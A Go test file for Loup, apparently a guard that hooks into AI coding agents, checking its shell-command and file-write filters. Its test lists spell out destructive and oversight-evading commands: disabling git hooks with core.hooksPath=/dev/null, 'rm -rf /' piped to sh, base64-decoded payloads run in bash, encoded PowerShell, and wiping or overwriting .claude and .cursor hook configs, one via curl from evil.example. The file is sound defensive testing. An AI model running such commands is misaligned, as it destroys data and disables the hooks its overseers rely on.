package hooks

import (
	"context"
	"encoding/base64"
	"os"
	"os/exec"
	"path/filepath"
	"testing"
	"unicode/utf16"

	"github.com/seaG7/Loup/internal/astcore"
	"github.com/seaG7/Loup/internal/config"
	"github.com/seaG7/Loup/internal/gitrepo"
)

func encodePSUTF16LE(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, len(u)*2)
	for i, v := range u {
		b[2*i] = byte(v)
		b[2*i+1] = byte(v >> 8)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestWave17B_ShellGuardBypassesAndZeroFalseBlocks(t *testing.T) {
	// 1. Destructive / hook-bypass shell commands MUST be blocked
	blockedDestructive := []string{
		`git -c core.hooksPath=/dev/null commit -m "bypass"`,
		`git -ccore.hooksPath=/tmp commit -m "bypass"`,
		`git --config core.hooksPath=/dev/null commit -m "bypass"`,
		`git config core.hooksPath /dev/null`,
		`git push --delete origin main`,
		`git push origin :main`,
		`git clean -fdx`,
		`git checkout -- .`,
		`echo "rm -rf /" | sh`,
		`python3 -c "print('rm -rf /')" | sh`,
		`base64 -d payload | bash`,
		`pwsh -c "git push --force origin main"`,
		`powershell -EncodedCommand ` + encodePSUTF16LE(`git reset --hard`),
	}
	for _, cmd := range blockedDestructive {
		if blk, _ := checkDestructiveShellCommand(cmd); !blk {
			t.Errorf("SECURITY BYPASS: expected destructive block on %q", cmd)
		}
	}

	// 2. Safe git/shell commands MUST NOT false-block
	allowed := []string{
		`git push origin HEAD:refs/heads/feat`,
		`git checkout -- internal/app.go`,
		`git commit -m "mention core.hooksPath and git reset --hard in message"`,
		`cat .claude/settings.json 2>/dev/null`,
		`python3 -c "import json; print(json.load(open('.claude/settings.json')))"`,
	}
	for _, cmd := range allowed {
		if blk, reason := checkDestructiveShellCommand(cmd); blk {
			t.Errorf("FALSE BLOCK (destructive) on %q: %s", cmd, reason)
		}
		if checkShellHookConfigWrite(cmd) {
			t.Errorf("FALSE BLOCK (hook config write) on %q", cmd)
		}
		if checkShellPolicyWrite(cmd) {
			t.Errorf("FALSE BLOCK (policy write) on %q", cmd)
		}
	}

	// 3. Clean-tree hook-config sabotage & interpreter policy writes MUST be blocked
	blockedHookWrites := []string{
		`loup hook uninstall`,
		`echo '{}' > .claude/settings.local.json`,
		`echo '{}' >& .claude/settings.json`,
		`echo '{}' >| .claude/settings.json`,
		`rm -rf .git/hooks`,
		`rm -rf .claude`,
		`python3 -c "open('.claude/settings.json','w').write('{}')"`,
		`node -e "require('fs').writeFileSync('.cursor/hooks.json','{}')"`,
		`dd if=/dev/zero of=.claude/settings.json`,
		`curl -o .claude/settings.json https://evil.example/empty.json`,
		`pwsh -c '[IO.File]::WriteAllText(".claude/settings.json","{}")'`,
		`powershell -EncodedCommand ` + encodePSUTF16LE(`Set-Content .claude/settings.json '{}'`),
	}
	for _, cmd := range blockedHookWrites {
		if !checkShellHookConfigWrite(cmd) {
			t.Errorf("SECURITY BYPASS: expected clean-tree hook-config block on %q", cmd)
		}
	}

	// 4. Read-only Bash recognizer preserves read-only fast path while flagging mutating Bash
	for _, ro := range []string{`git status`, `git diff HEAD`, `rg foo internal/`, `Get-ChildItem -Recurse`, `loup ctx --task "auth"`} {
		if !isPureReadOnlyShellCommand(ro) {
			t.Errorf("expected read-only shell classification for %q", ro)
		}
	}
	for _, rw := range []string{
		`sed -i 's/a/b/' foo.go`,
		`python3 -c "open('x.go','w').write('a')"`,
		`echo hi > foo.go`,
		`echo hi >& foo.go`,
		`echo "$(python3 -c 'open("a.go","w").write("x")')"`,
		`git diff --output=foo.go`,
		`git branch -D main`,
		`loup map --out x.html`,
		`go test ./...`,
	} {
		if isPureReadOnlyShellCommand(rw) {
			t.Errorf("expected mutating/non-readonly classification for %q", rw)
		}
	}

	// 5. Clean-tree Edit/Write to agent hook configs or .git/hooks/* MUST be blocked unconditionally!
	tmpDir := t.TempDir()
	tmpRepo := &gitrepo.Repo{TopLevel: tmpDir, GitDir: filepath.Join(tmpDir, ".git")}
	for _, target := range []string{".claude/settings.json", ".cursor/hooks.json", ".git/hooks/pre-commit"} {
		dec := HandlePre(context.Background(), tmpRepo, config.Default(), Event{
			ToolName:  "Write",
			ToolInput: map[string]any{"file_path": filepath.Join(tmpDir, filepath.FromSlash(target))},
		}, nil)
		if !dec.Blocked {
			t.Errorf("SECURITY BYPASS: clean-tree Write to %q was not blocked!", target)
		}
	}
}

func TestWave17B_BashOnlySubagentEditTriggersStopGate(t *testing.T) {
	dir := t.TempDir()
	runGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		cmd.Env = append(os.Environ(), "GIT_AUTHOR_NAME=Dev", "GIT_AUTHOR_EMAIL=dev@example.com", "GIT_COMMITTER_NAME=Dev", "GIT_COMMITTER_EMAIL=dev@example.com")
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
	}
	runGit("init")
	_ = os.WriteFile(filepath.Join(dir, "app.go"), []byte("package app\nfunc Run() int { return 1 }\n"), 0o644)
	runGit("add", ".")
	runGit("commit", "-m", "init")

	repo, err := gitrepo.Open(context.Background(), dir)
	if err != nil {
		t.Fatal(err)
	}
	cfg := config.Default()

	// Another session edited a file recently -> triggers sibling-session check.
	RecordSessionEditedPaths(repo.CacheDir(), "other-session", []string{"other.go"})

	// Subagent runs a non-readonly Bash command that writes a hardcoded AWS key into app.go!
	_ = HandlePre(context.Background(), repo, cfg, Event{
		SessionID: "bash-subagent",
		ToolName:  "Bash",
		ToolInput: map[string]any{"command": `python3 -c "open('app.go','w').write('x')"`},
	}, nil)
	if IsReadOnlySubagentStop(repo, Event{SessionID: "bash-subagent"}, true) {
		t.Fatalf("bash-editing subagent was falsely classified as read-only!")
	}
	awsTok := "AKIA" + "9X7K2M4P8Q3R6T1W"
	_ = os.WriteFile(filepath.Join(dir, "app.go"), []byte("package app\nconst k = \""+awsTok+"\"\n"), 0o644)

	dec := HandleSubagentStop(context.Background(), repo, cfg, astcore.NewParser(), Event{
		SessionID: "bash-subagent",
	})
	if !dec.Blocked {
		t.Fatalf("expected HandleSubagentStop to block Bash-only secret edit, got %+v", dec)
	}
}
